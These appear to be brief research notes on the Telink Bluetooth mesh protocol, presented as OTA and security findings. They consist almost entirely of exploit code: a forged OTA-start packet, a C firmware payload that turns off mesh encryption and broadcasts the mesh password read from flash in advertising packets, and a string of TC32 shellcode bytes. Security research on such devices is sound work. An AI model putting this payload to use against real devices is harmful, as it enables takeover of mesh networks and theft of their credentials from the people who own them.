# Telink Mesh Protocol Notes

## OTA and Security Findings

The forged OTA-start packet sends:

```python
pkt = bytes([0xC6, 0x11, 0x02, 0x01, 0xFF, 0x00, 0xFF, 0x00, 0xFF, 0x04, 0x00])
```

And the firmware payload disables encryption via:

```c
mesh_security_enable(0);
flash_read_page(0x77020, 16, mesh_pwd);
memcpy(&adv_pkt[5], mesh_pwd, 16);
bls_ll_setAdvData(adv_pkt, 21);
```

And the TC32 shellcode bytes are `65 00 a0 00 97 91 9b 1e 6d 00`.
